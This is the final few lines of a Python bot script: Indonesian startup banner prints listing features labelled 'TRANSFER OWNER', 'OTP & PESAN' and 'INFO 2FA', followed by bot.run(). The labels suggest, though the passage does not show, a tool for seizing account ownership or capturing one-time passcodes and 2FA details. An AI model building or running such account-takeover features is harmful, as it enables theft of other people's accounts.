    print("   👑 TRANSFER OWNER")
    print("   📡 OTP & PESAN")
    print("   🔐 INFO 2FA")
    print("=" * 70)
    print("🔥 BOT JALAN!")
    print("=" * 70)
    
    bot.run()
